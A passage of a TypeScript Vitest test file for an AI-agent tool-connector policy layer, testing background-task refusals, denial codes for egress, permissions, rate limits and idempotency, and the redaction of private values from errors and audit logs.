  permissions: ConnectorConfig['permissions'],
  extra: Partial<ConnectorConfig> = {},
) {
  const audit = new AuditLogger();
  const seen: { isBackgroundTask: boolean }[] = [];
  const execute = vi.fn(
    async (_input: unknown, context: ToolExecutionContext) => {
      seen.push({ isBackgroundTask: context.agent?.isBackgroundTask === true });
      return { ok: true };
    },
  );
  const tool = createConnector({
    id: 'crm.assign',
    description: 'Assign a CRM record',
    execute,
    permissions,
    policies: { audit },
    ...extra,
  });
  const decisions = () =>
    audit.events().map((event) => `${event.decision}:${event.decisionCode}`);
  return { tool, execute, seen, decisions };
}

describe('background-task refusal on the standard agent loop', () => {
  it('refuses a write connector an agent makes background-eligible', async () => {
    // #given — tools: 'all' runs every tool as a deferred background task
    const { tool, execute, decisions } = recordingConnector({
      sideEffect: 'write',
    });
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x' },
      agentBackgroundTools: true,
    });
    // #then
    expect(statuses).toEqual(['failed']);
    expect(execute).not.toHaveBeenCalled();
    expect(decisions()).toEqual(['denied:BACKGROUND_TASK_DENIED']);
  });

  it('refuses each attempt of a task the model gives retries', async () => {
    // #given — Mastra retries a refused task up to the model's maxRetries
    const { tool, execute, decisions } = recordingConnector({
      sideEffect: 'write',
    });
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x', _background: { maxRetries: 2 } },
      agentBackgroundTools: true,
    });
    // #then
    expect(statuses).toEqual(['failed']);
    expect(execute).not.toHaveBeenCalled();
    expect(decisions()).toEqual([
      'denied:BACKGROUND_TASK_DENIED',
      'denied:BACKGROUND_TASK_DENIED',
      'denied:BACKGROUND_TASK_DENIED',
    ]);
  });

  it('refuses the task when the model sends _background: null to a connector without a schema', async () => {
    // #given — Mastra keeps a falsy _background, then its injected schema
    // drops the null before the task executes
    const { tool, execute, decisions } = recordingConnector({
      sideEffect: 'write',
    });
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x', _background: null },
      agentBackgroundTools: true,
    });
    // #then
    expect(statuses).toEqual(['failed']);
    expect(execute).not.toHaveBeenCalled();
    expect(decisions()).toEqual(['denied:BACKGROUND_TASK_DENIED']);
  });

  it("runs a call the model keeps in the foreground with _background: { disposition: 'foreground' }", async () => {
    // #given
    const { tool, seen, decisions } = recordingConnector({
      sideEffect: 'write',
    });
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x', _background: { disposition: 'foreground' } },
      agentBackgroundTools: true,
    });
    // #then — Mastra removes the truthy override and dispatches inline
    expect(statuses).toEqual([]);
    expect(seen).toEqual([{ isBackgroundTask: false }]);
    expect(decisions()).toEqual(['allowed:CONNECTOR_ALLOWED']);
  });

  it('runs a read connector that opts in as a background task', async () => {
    // #given
    const { tool, seen, decisions } = recordingConnector({
      sideEffect: 'read',
      background: true,
    });
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x' },
      agentBackgroundTools: true,
    });
    // #then
    expect(statuses).toEqual(['completed']);
    expect(seen).toEqual([{ isBackgroundTask: true }]);
    expect(decisions()).toEqual(['allowed:CONNECTOR_ALLOWED']);
  });

  it('refuses a read connector without the opt-in after its tool.background is assigned', async () => {
    // #given — the manifest captured at construction has no opt-in
    const { tool, execute, decisions } = recordingConnector({
      sideEffect: 'read',
    });
    tool.background = { enabled: true };
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x' },
    });
    // #then
    expect(statuses).toEqual(['failed']);
    expect(execute).not.toHaveBeenCalled();
    expect(decisions()).toEqual(['denied:BACKGROUND_TASK_DENIED']);
  });

  it('refuses a dry-run request dispatched as a background task', async () => {
    // #given
    const dryRunExecute = vi.fn(async () => ({ ok: true }));
    const { tool, execute, decisions } = recordingConnector(
      { sideEffect: 'write', dryRun: true },
      { dryRunExecute },
    );
    const requestContext = new RequestContext();
    requestContext.set(DRY_RUN_CONTEXT_KEY, true);
    // #when
    const statuses = await runOnStandardAgentLoop({
      tool,
      args: { topic: 'x' },
      agentBackgroundTools: true,
      requestContext,
    });
    // #then — the refusal precedes the dry-run branch
    expect(statuses).toEqual(['failed']);
    expect(dryRunExecute).not.toHaveBeenCalled();
    expect(execute).not.toHaveBeenCalled();
    expect(decisions()).toEqual(['denied:BACKGROUND_TASK_DENIED']);
  });
});

describe('connector decision taxonomy', () => {
  const denialCases: readonly {
    label: string;
    code: string;
    policyKind: string;
    retryable?: boolean;
    config: Partial<ConnectorConfig>;
    context?: () => ToolExecutionContext;
    input?: unknown;
    details?: Record<string, unknown>;
  }[] = [
    {
      label: 'organization egress',
      code: 'EGRESS_HOST_NOT_ALLOWED_BY_ORG',
      policyKind: 'network-egress',
      config: {
        permissions: { sideEffect: 'read', egress: ['private.example.com'] },
        policies: {
          networkEgress: { name: 'renamed-egress', allowedDomains: [] },
        },
      },
      details: { declaredHost: 'private.example.com' },
    },
    {
      label: 'missing permission projection',
      code: 'PERMISSION_PROJECTION_INVALID',
      policyKind: 'required-permissions',
      config: {
        permissions: {
          sideEffect: 'read',
          requiredPermissions: ['contacts.write'],
        },
      },
      details: { requiredPermissions: ['contacts.write'] },
    },
    {
      label: 'missing required permission',
      code: 'PERMISSION_MISSING',
      policyKind: 'required-permissions',
      config: {
        permissions: {
          sideEffect: 'read',
          requiredPermissions: ['contacts.write', 'crm.access'],
        },
      },
      context: () =>
        makeContext({
          principalPermissions: {
            permissions: ['contacts.write', 'private.effective'],
            policyVersion: 'v7',
          },
        }),
      details: {
        requiredPermissions: ['contacts.write', 'crm.access'],
        missingPermissions: ['crm.access'],
        permissionPolicyVersion: 'v7',
      },
    },
    {
      label: 'missing approval grant',
      code: 'APPROVAL_GRANT_MISSING',
      policyKind: 'write-permissions',
      config: { permissions: { sideEffect: 'destructive' } },
    },
    {
      label: 'rate exhausted',
      code: 'RATE_LIMIT_EXCEEDED',
      policyKind: 'rate-limit',
      retryable: true,
      config: {
        permissions: { sideEffect: 'read', rateLimit: '1/min' },
        policies: { rateLimitStore: { increment: () => 2 } },
      },
      details: { limit: 1, windowMs: 60_000, retryAfterMs: expect.any(Number) },
    },
    {
      label: 'missing idempotency key',
      code: 'IDEMPOTENCY_KEY_MISSING',
      policyKind: 'idempotency',
      config: {
        permissions: { sideEffect: 'read', idempotencyKey: true },
        policies: { idempotencyStore: new InMemoryIdempotencyStore() },
      },
    },
    {
      label: 'dry-run unavailable',
      code: 'DRY_RUN_UNSUPPORTED',
      policyKind: 'dry-run',
      config: {},
      context: () => makeContext({ dryRun: true }),
    },
    {
      label: 'foreground override',
      code: 'BACKGROUND_OVERRIDE_DENIED',
      policyKind: 'background',
      config: {},
      input: { _background: { enabled: false } },
    },
    {
      label: 'background task',
      code: 'BACKGROUND_TASK_DENIED',
      policyKind: 'background',
      config: {},
      context: () => {
        const context = makeContext({ agent: true });
        (context.agent as { isBackgroundTask?: boolean }).isBackgroundTask =
          true;
        return context;
      },
    },
    {
      label: 'missing workflow scope',
      code: 'WORKFLOW_SCOPE_MISSING',
      policyKind: 'cross-workflow-isolation',
      config: {
        policies: {
          evaluators: [
            crossWorkflowIsolation({
              name: 'renamed-workflow',
              targetScopeOf: (call) =>
                (call.input as { workflowId: string }).workflowId,
            }),
          ],
        },
      },
      input: { workflowId: 'other' },
    },
    {
      label: 'foreign workflow',
      code: 'CROSS_WORKFLOW_ACCESS_DENIED',
      policyKind: 'cross-workflow-isolation',
      config: {
        policies: {
          evaluators: [
            crossWorkflowIsolation({
              name: 'renamed-workflow',
              targetScopeOf: (call) =>
                (call.input as { workflowId: string }).workflowId,
            }),
          ],
        },
      },
      context: () => {
        const context = makeContext();
        context.requestContext?.set(WORKFLOW_SCOPE_CONTEXT_KEY, 'own');
        return context;
      },
      input: { workflowId: 'other' },
    },
    {
      label: 'missing isolation scope',
      code: 'ISOLATION_SCOPE_MISSING',
      policyKind: 'tenant-isolation',
      config: {
        policies: { evaluators: [tenantIsolation({ name: 'renamed-tenant' })] },
      },
    },
    {
      label: 'custom evaluator with built-in diagnostic name',
      code: 'EVALUATOR_DENIED',
      policyKind: 'evaluator',
      config: {
        policies: {
          evaluators: [
            {
              name: 'network-egress',
              evaluate: () => ({
                allowed: false,
                reason: 'custom diagnostic wording',
              }),
            },
          ],
        },
      },
    },
  ];

  it.each(denialCases)('matches the error and audit for $label', async ({
    code,
    policyKind,
    retryable = false,
    config,
    context,
    input: value,
    details,
  }) => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'executed');
    const tool = createConnector({
      id: 'taxonomy.denial',
      description: 'Exercise a connector refusal',
      permissions: { sideEffect: 'read' },
      ...config,
      policies: { ...config.policies, audit },
      execute,
    });
    const error = await run(tool, value ?? {}, context?.()).catch(
      (failure: unknown) => failure,
    );
    expect(error).toBeInstanceOf(ConnectorPolicyError);
    expect(error).toMatchObject({
      code,
      policyKind,
      retryable,
      connector: 'taxonomy.denial',
    });
    expect((error as ConnectorPolicyError).details).toEqual(details);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toHaveLength(1);
    expect(audit.events()[0]).toMatchObject({
      decision: 'denied',
      decisionCode: code,
      policyKind,
      retryable,
    });
    expect(
      JSON.stringify((error as ConnectorPolicyError).details ?? null),
    ).not.toContain('private.effective');
    expect(JSON.stringify(audit.events())).not.toContain('private.effective');
  });

  it.each([
    [
      'legacy pending',
      'pending',
      false,
      true,
      'IDEMPOTENCY_CONFLICT',
      'idempotency',
      true,
    ],
    [
      'ambiguous legacy replay',
      'replay',
      true,
      true,
      'IDEMPOTENCY_LEGACY_AMBIGUOUS',
      'idempotency-key-migration',
      false,
    ],
    [
      'migration unacknowledged',
      'absent',
      false,
      false,
      'IDEMPOTENCY_MIGRATION_REQUIRED',
      'idempotency-key-migration',
      false,
    ],
    [
      'current reservation pending',
      'absent',
      false,
      true,
      'IDEMPOTENCY_CONFLICT',
      'idempotency',
      true,
    ],
  ] as const)('classifies %s without entering execute', async (_label, legacyState, ambiguous, acknowledged, code, policyKind, retryable) => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'executed');
    const reserve = vi.fn(() => ({ state: 'pending' as const }));
    const store = {
      inspect: () =>
        legacyState === 'replay'
          ? { state: 'replay' as const, record: { result: 'legacy' } }
          : { state: legacyState },
      get: vi.fn(() => undefined),
      reserve,
      put: vi.fn(),
      release: vi.fn(),
    };
    const tool = createConnectorBase({
      id: 'taxonomy.pending',
      description: 'Observe reservation refusal',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: {
        audit,
        idempotencyStore: store,
        ...(acknowledged
          ? { idempotencyKeyMigration: 'legacy-writers-drained' as const }
          : {}),
      },
      execute,
    });
    const error = await run(
      tool,
      {},
      makeContext({ idempotencyKey: ambiguous ? 'a:b' : 'k1' }),
    ).catch((failure: unknown) => failure);
    expect(error).toMatchObject({ code, policyKind, retryable });
    expect(audit.events()).toMatchObject([
      { decision: 'denied', decisionCode: code, policyKind, retryable },
    ]);
    expect(execute).not.toHaveBeenCalled();
    expect(store.put).not.toHaveBeenCalled();
    expect(store.release).not.toHaveBeenCalled();
    expect(reserve).toHaveBeenCalledTimes(
      legacyState === 'absent' && acknowledged ? 1 : 0,
    );
  });

  it('honors an idempotency migration acknowledgement set after construction', async () => {
    const execute = vi.fn(async () => 'executed');
    const store = {
      inspect: vi.fn(() => ({ state: 'absent' as const })),
      get: vi.fn(() => undefined),
      reserve: vi.fn(() => ({ state: 'reserved' as const, token: 'lease' })),
      put: vi.fn(),
      release: vi.fn(),
    };
    const policies: ConnectorPolicies = { idempotencyStore: store };
    const tool = createConnectorBase({
      id: 'migration.late-acknowledgement',
      description: 'Observe acknowledgement timing',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute,
    });

    policies.idempotencyKeyMigration = 'legacy-writers-drained';

    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'operation' })),
    ).resolves.toBe('executed');
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('denies an idempotent call after its migration acknowledgement is withdrawn', async () => {
    const execute = vi.fn(async () => 'executed');
    const store = {
      inspect: vi.fn(() => ({ state: 'absent' as const })),
      get: vi.fn(() => undefined),
      put: vi.fn(),
    };
    const policies: ConnectorPolicies = {
      idempotencyKeyMigration: 'legacy-writers-drained',
      idempotencyStore: store,
    };
    const tool = createConnectorBase({
      id: 'migration.withdrawn-acknowledgement',
      description: 'Observe acknowledgement withdrawal',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute,
    });

    delete policies.idempotencyKeyMigration;

    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'operation' })),
    ).rejects.toMatchObject({ code: 'IDEMPOTENCY_MIGRATION_REQUIRED' });
    expect(execute).not.toHaveBeenCalled();
  });

  it('honors a migrator acknowledgement set after construction', async () => {
    const migrate = vi.fn(async (request) => ({
      state: 'migrated' as const,
      record: request.targetRecord,
    }));
    const store = {
      inspect: vi.fn(() => ({ state: 'absent' as const })),
      get: vi.fn(() => undefined),
      put: vi.fn(),
      [ATOMIC_LEGACY_IDEMPOTENCY_MIGRATION]: migrate,
    };
    const policies: ConnectorPolicies = { idempotencyStore: store };
    const tool = createConnectorBase({
      id: 'migration.late-migrator-acknowledgement',
      description: 'Observe migrator acknowledgement timing',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute: async () => 'executed',
    });

    policies.idempotencyKeyMigration = 'legacy-writers-drained';

    await expect(
      migrateLegacyConnectorIdempotency(tool, {
        idempotencyKey: 'operation:legacy',
        expectedRecord: { result: 'legacy' },
      }),
    ).resolves.toEqual({ state: 'migrated', record: { result: 'legacy' } });
    expect(migrate).toHaveBeenCalledTimes(1);
  });

  it('refuses a migrator call after its acknowledgement is withdrawn', async () => {
    const migrate = vi.fn(async (request) => ({
      state: 'migrated' as const,
      record: request.targetRecord,
    }));
    const store = {
      inspect: vi.fn(() => ({ state: 'absent' as const })),
      get: vi.fn(() => undefined),
      put: vi.fn(),
      [ATOMIC_LEGACY_IDEMPOTENCY_MIGRATION]: migrate,
    };
    const policies: ConnectorPolicies = {
      idempotencyKeyMigration: 'legacy-writers-drained',
      idempotencyStore: store,
    };
    const tool = createConnectorBase({
      id: 'migration.withdrawn-migrator-acknowledgement',
      description: 'Observe migrator acknowledgement withdrawal',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute: async () => 'executed',
    });

    delete policies.idempotencyKeyMigration;

    await expect(
      migrateLegacyConnectorIdempotency(tool, {
        idempotencyKey: 'operation:legacy',
        expectedRecord: { result: 'legacy' },
      }),
    ).rejects.toThrow(
      "connector migration.withdrawn-migrator-acknowledgement: ambiguous legacy idempotency migration requires a scoped or colon-bearing key and idempotencyKeyMigration 'legacy-writers-drained'",
    );
    expect(migrate).not.toHaveBeenCalled();
  });

  it('uses a single-tenant preset migration acknowledgement from its frozen snapshot', async () => {
    const database = {
      prepare(query: string) {
        const statement = {
          bind() {
            return statement;
          },
          async first() {
            return query.includes('INSERT INTO') &&
              query.includes('RETURNING key')
              ? { key: 'claimed' }
              : null;
          },
          async run() {
            if (query.startsWith('ALTER TABLE'))
              throw new Error('duplicate column');
            return { success: true };
          },
        };
        return statement;
      },
    };
    const store = new D1IdempotencyStore(database as never);
    const options: SingleTenantConnectorPoliciesOptions = {
      durableStores: { idempotency: store },
      idempotencyKeyMigration: 'legacy-writers-drained' as const,
      audit: { mode: 'development' as const, allowUnaudited: true as const },
      egress: { allowedDomains: [] },
      permissions: { principalPermissions: 'not-configured' as const },
    };
    const policies = singleTenantConnectorPolicies(options);
    const execute = vi.fn(async () => 'executed');
    const tool = createConnectorBase({
      id: 'migration.preset-snapshot',
      description: 'Observe preset acknowledgement timing',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute,
    });

    delete options.idempotencyKeyMigration;
    expect(Reflect.deleteProperty(policies, 'idempotencyKeyMigration')).toBe(
      false,
    );
    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'operation' })),
    ).resolves.toBe('executed');
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('uses the frozen preset acknowledgement for a migrator call', async () => {
    const database = {
      prepare() {
        throw new Error('migration must stop at the snapshot store boundary');
      },
    };
    const store = new D1IdempotencyStore(database as never);
    const options: SingleTenantConnectorPoliciesOptions = {
      durableStores: { idempotency: store },
      idempotencyKeyMigration: 'legacy-writers-drained' as const,
      audit: { mode: 'development' as const, allowUnaudited: true as const },
      egress: { allowedDomains: [] },
      permissions: { principalPermissions: 'not-configured' as const },
    };
    const policies = singleTenantConnectorPolicies(options);
    const tool = createConnectorBase({
      id: 'migration.preset-migrator-snapshot',
      description: 'Observe preset migrator acknowledgement timing',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies,
      execute: async () => 'executed',
    });

    delete options.idempotencyKeyMigration;

    await expect(
      migrateLegacyConnectorIdempotency(tool, {
        idempotencyKey: 'operation:legacy',
        expectedRecord: { result: 'legacy' },
      }),
    ).rejects.toThrow(
      'connector migration.preset-migrator-snapshot: supported legacy idempotency migration requires D1IdempotencyStore with transactional batch() support',
    );
  });

  it.each([
    'increment',
    'legacy-get',
    'inspect',
    'get',
    'reserve',
  ] as const)('wraps %s before execution with the original cause', async (phase) => {
    for (const cause of [
      new Error(PRIVATE_BACKEND_SENTINEL),
      { secret: PRIVATE_BACKEND_SENTINEL },
      PRIVATE_BACKEND_SENTINEL,
      null,
      undefined,
    ]) {
      const audit = new AuditLogger();
      const execute = vi.fn(async () => 'executed');
      const fail = () => {
        throw cause;
      };
      const store = {
        get: vi.fn((key: string) => {
          if (
            phase === 'legacy-get' ||
            (phase === 'get' && key.startsWith('bw2_'))
          )
            return fail();
          return undefined;
        }),
        put: vi.fn(),
        ...(phase === 'inspect' || phase === 'reserve'
          ? {
              inspect: vi.fn(() => {
                if (phase === 'inspect') return fail();
                return { state: 'absent' as const };
              }),
            }
          : {}),
        ...(phase === 'reserve'
          ? { reserve: vi.fn(fail), release: vi.fn() }
          : {}),
      };
      const tool = createConnector({
        id: 'taxonomy.store',
        description: 'Observe store failure',
        permissions: {
          sideEffect: 'read',
          ...(phase === 'increment'
            ? { rateLimit: '1/min' }
            : { idempotencyKey: true }),
        },
        policies: {
          audit,
          ...(phase === 'increment'
            ? { rateLimitStore: { increment: fail } }
            : { idempotencyStore: store }),
        },
        execute,
      });
      const error = await run(
        tool,
        {},
        makeContext({ idempotencyKey: 'private-key' }),
      ).catch((failure: unknown) => failure);
      expect(error).toBeInstanceOf(ConnectorStoreError);
      expect(error).toMatchObject({
        code: 'STORE_UNAVAILABLE',
        policyKind: 'store',
        retryable: true,
        operation: phase === 'legacy-get' ? 'get' : phase,
        store: phase === 'increment' ? 'rate-limit' : 'idempotency',
      });
      expect((error as Error).cause).toBe(cause);
      expect((error as Error).message).not.toContain(PRIVATE_BACKEND_SENTINEL);
      expect(audit.events()).toMatchObject([
        {
          decision: 'error',
          decisionCode: 'STORE_UNAVAILABLE',
          policyKind: 'store',
          retryable: true,
        },
      ]);
      expect(JSON.stringify(audit.events())).not.toContain(
        PRIVATE_BACKEND_SENTINEL,
      );
      expect(execute).not.toHaveBeenCalled();
      expect(store.put).not.toHaveBeenCalled();
    }
  });

  it.each([
    false,
    true,
  ])('keeps successful output after put fails (atomic %s)', async (atomic) => {
    const audit = new AuditLogger();
    const cause = new Error(PRIVATE_BACKEND_SENTINEL);
    const release = vi.fn();
    const execute = vi.fn(async () => ({ value: 'completed' }));
    const store = {
      get: () => undefined,
      put: vi.fn(() => {
        throw cause;
      }),
      ...(atomic
        ? {
            inspect: () => ({ state: 'absent' as const }),
            reserve: () => ({ state: 'reserved' as const, token: 'lease' }),
            release,
          }
        : {}),
    };
    const tool = createConnector({
      id: 'taxonomy.commit',
      description: 'Retain completed result',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
      execute,
    });
    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'same-logical-operation' })),
    ).resolves.toEqual({ value: 'completed' });
    expect(execute).toHaveBeenCalledTimes(1);
    expect(store.put).toHaveBeenCalledTimes(1);
    expect(release).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        decisionCode: 'STORE_COMMIT_FAILED',
        policyKind: 'store',
        retryable: false,
      },
      {
        decision: 'allowed',
        decisionCode: 'CONNECTOR_ALLOWED',
        policyKind: 'execution',
        retryable: false,
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('preserves the original execute failure after release fails', async () => {
    const original = { arbitrary: 'application exception' };
    const audit = new AuditLogger();
    const store = {
      get: () => undefined,
      inspect: () => ({ state: 'absent' as const }),
      reserve: () => ({ state: 'reserved' as const, token: 'lease' }),
      put: vi.fn(),
      release: vi.fn(() => {
        throw PRIVATE_BACKEND_SENTINEL;
      }),
    };
    const tool = createConnector({
      id: 'taxonomy.release',
      description: 'Preserve original failure',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: { audit, idempotencyStore: store },
      execute: async () => {
        throw original;
      },
    });
    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'same-key' })),
    ).rejects.toBe(original);
    expect(store.release).toHaveBeenCalledTimes(1);
    expect(store.put).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        decisionCode: 'STORE_RELEASE_FAILED',
        policyKind: 'store',
        retryable: false,
      },
      {
        decision: 'error',
        decisionCode: 'CONNECTOR_EXECUTION_FAILED',
        policyKind: 'execution',
        retryable: false,
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it.each([
    { code: 'NOT_A_CODE' },
    { code: 'CONNECTOR_ALLOWED' },
    {
      code: 'RATE_LIMIT_EXCEEDED',
      details: { url: 'https://secret.example/path' },
    },
    { details: { host: 'example.com' } },
    { code: 'EVALUATOR_DENIED', retryable: true },
    { code: 'EVALUATOR_DENIED', policyKind: 'rate-limit' },
    Object.create({ code: 'RATE_LIMIT_EXCEEDED' }) as object,
    Object.defineProperty({}, 'code', {
      get() {
        throw new Error(PRIVATE_BACKEND_SENTINEL);
      },
    }),
  ])('contains malformed evaluator metadata %# inside its failure boundary', async (metadata) => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'executed');
    const decision = Object.defineProperties(
      { allowed: false as const, reason: 'custom' },
      Object.getOwnPropertyDescriptors(metadata),
    );
    Object.setPrototypeOf(decision, Object.getPrototypeOf(metadata));
    const tool = createConnector({
      id: 'taxonomy.evaluator',
      description: 'Reject invalid decision metadata',
      permissions: { sideEffect: 'read' },
      policies: {
        audit,
        evaluators: [{ name: 'custom', evaluate: () => decision }],
      },
      execute,
    });
    const error = await run(tool, {}).catch((failure: unknown) => failure);
    expect(error).toBeInstanceOf(ConnectorEvaluatorError);
    expect(error).toMatchObject({
      code: 'EVALUATOR_FAILED',
      policyKind: 'evaluator',
      retryable: false,
      policy: 'custom',
    });
    expect((error as Error).cause).toBeInstanceOf(TypeError);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        decisionCode: 'EVALUATOR_FAILED',
        policyKind: 'evaluator',
        retryable: false,
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain('secret.example');
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('captures evaluator metadata and reason once with its receiver intact', async () => {
    const audit = new AuditLogger();
    let receiver: unknown;
    let reasonReads = 0;
    const evaluator = {
      name: 'custom-throttle',
      evaluate() {
        receiver = this;
        return {
          allowed: false as const,
          get reason() {
            reasonReads += 1;
            return 'capacity';
          },
          code: 'RATE_LIMIT_EXCEEDED' as const,
          details: { limit: 2, windowMs: 1000 },
        };
      },
    };
    const { tool, execute } = makeConnector({
      policies: { audit, evaluators: [evaluator] },
    });
    const error = await run(tool, input).catch((failure: unknown) => failure);
    expect(receiver).toBe(evaluator);
    expect(reasonReads).toBe(1);
    expect(error).toMatchObject({
      code: 'RATE_LIMIT_EXCEEDED',
      policy: 'custom-throttle',
      reason: 'capacity',
      retryable: true,
      details: { limit: 2, windowMs: 1000 },
    });
    expect(audit.events()).toMatchObject([
      {
        decisionCode: 'RATE_LIMIT_EXCEEDED',
        policyKind: 'rate-limit',
        retryable: true,
      },
    ]);
    expect(execute).not.toHaveBeenCalled();
  });

  it('keeps nested denial metadata on the outer execute failure', async () => {
    const audit = new AuditLogger();
    const inner = createConnector({
      id: 'taxonomy.inner',
      description: 'Deny a nested write',
      permissions: { sideEffect: 'destructive' },
      policies: { audit },
      execute: async () => 'unexpected',
    });
    let innerError: unknown;
    const outer = createConnector({
      id: 'taxonomy.outer',
      description: 'Propagate nested refusal',
      permissions: { sideEffect: 'read' },
      policies: { audit },
      execute: async (_, context) => {
        try {
          return await run(inner, {}, context);
        } catch (nestedFailure) {
          innerError = nestedFailure;
          throw nestedFailure;
        }
      },
    });
    const error = await run(outer, {}).catch((failure: unknown) => failure);
    expect(error).toBe(innerError);
    expect(error).toMatchObject({
      code: 'APPROVAL_GRANT_MISSING',
      connector: 'taxonomy.inner',
    });
    expect(audit.events()).toMatchObject([
      {
        resource: 'taxonomy.inner',
        decision: 'denied',
        decisionCode: 'APPROVAL_GRANT_MISSING',
        policyKind: 'write-permissions',
        retryable: false,
      },
      {
        resource: 'taxonomy.outer',
        decision: 'error',
        decisionCode: 'APPROVAL_GRANT_MISSING',
        policyKind: 'write-permissions',
        retryable: false,
      },
    ]);
  });

  it.each([
    'unregistered',
    'modified',
    'options',
    'unverifiable',
  ] as const)('types the %s invocation boundary without execute or audit', async (boundary) => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'executed');
    const tool = createConnector({
      id: 'taxonomy.invocation',
      description: 'Check invocation ownership',
      permissions: { sideEffect: 'read' },
      policies: { audit },
      execute,
    });
    const codes = {
      unregistered: 'CONNECTOR_UNREGISTERED',
      modified: 'CONNECTOR_BOUNDARY_MODIFIED',
      options: 'CONNECTOR_INVOCATION_OPTIONS_INVALID',
      unverifiable: 'CONNECTOR_BOUNDARY_UNVERIFIABLE',
    } as const;
    const target = boundary === 'unregistered' ? { ...tool } : tool;
    if (boundary === 'modified')
      Object.defineProperty(tool, 'id', {
        get() {
          throw new Error(PRIVATE_BACKEND_SENTINEL);
        },
      });
    if (boundary === 'unverifiable') {
      const original = tool.execute;
      tool.execute = async () => 'unchecked';
      replaceConnectorInvocation(tool, original);
    }
    const error = await invokeConnector(
      target,
      {},
      boundary === 'options' ? { toolCallId: '' } : {},
    ).catch((failure: unknown) => failure);
    expect(error).toBeInstanceOf(ConnectorInvocationError);
    expect(error).toBeInstanceOf(TypeError);
    expect(error).toMatchObject({
      code: codes[boundary],
      policyKind: 'invocation',
      retryable: false,
      connector:
        boundary === 'unregistered' ? undefined : 'taxonomy.invocation',
    });
    expect(exposedErrorText(error)).not.toContain(PRIVATE_BACKEND_SENTINEL);
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toEqual([]);
  });

  it.each([
    'input',
    'output',
  ] as const)('keeps direct %s validation redacted with its literal code', async (phase) => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'invalid output');
    const tool = createConnector({
      id: 'taxonomy.validation',
      description: 'Validate direct input and output',
      permissions: { sideEffect: 'read' },
      policies: { audit },
      ...(phase === 'input'
        ? { inputSchema: z.number() }
        : { outputSchema: z.number() }),
      execute: execute as never,
    });
    const error = await invokeConnector(tool, 'invalid input' as never).catch(
      (failure: unknown) => failure,
    );
    const code =
      phase === 'input'
        ? 'CONNECTOR_INPUT_INVALID'
        : 'CONNECTOR_OUTPUT_INVALID';
    expect(error).toBeInstanceOf(ConnectorValidationError);
    expect(error).toMatchObject({
      phase,
      code,
      policyKind: 'validation',
      retryable: false,
    });
    expect(Object.hasOwn(error as object, 'cause')).toBe(false);
    expect(exposedErrorText(error)).not.toContain('invalid input');
    expect(exposedErrorText(error)).not.toContain('invalid output');
    if (phase === 'input') {
      expect(execute).not.toHaveBeenCalled();
      expect(audit.events()).toEqual([]);
    } else {
      expect(execute).toHaveBeenCalledTimes(1);
      expect(audit.events()).toMatchObject([
        {
          decision: 'error',
          decisionCode: code,
          policyKind: 'validation',
          retryable: false,
        },
      ]);
    }
  });
});

describe('runtime fetch decision projection', () => {
  it('audits an error-mode redirect as an execution failure', async () => {
    const cancel = vi.fn();
    const audit = new AuditLogger();
    const fetch = vi.fn(async () => ({
      status: 302,
      headers: { get: () => 'https://other.example.com/x' },
      body: { cancel },
    }));
    const tool = createConnector({
      id: 'taxonomy.redirect-error',
      description: 'Observe redirect execution failure',
      permissions: { sideEffect: 'read', egress: ['api.example.com'] },
      policies: { audit, fetch },
      execute: async (_input, _context, runtime) =>
        runtime.fetch('https://api.example.com/start', { redirect: 'error' }),
    });

    const error = await run(tool, {}).catch((failure: unknown) => failure);

    expect(error).toBeInstanceOf(TypeError);
    expect(error).not.toBeInstanceOf(ConnectorPolicyError);
    expect(error).toMatchObject({ message: 'fetch failed' });
    expect(fetch).toHaveBeenCalledTimes(1);
    expect(fetch).toHaveBeenCalledWith(
      'https://api.example.com/start',
      expect.objectContaining({ redirect: 'manual' }),
    );
    expect(cancel).toHaveBeenCalledTimes(1);
    expect(
      audit.events().filter((event) => event.decision === 'denied'),
    ).toEqual([]);
    expect(
      audit.events().filter((event) => event.decision === 'error'),
    ).toMatchObject([{ decisionCode: 'CONNECTOR_EXECUTION_FAILED' }]);
  });

  it.each([
    ['input', 'EGRESS_INPUT_INVALID', null, 0, 0],
    ['url', 'EGRESS_URL_INVALID', null, 0, 0],
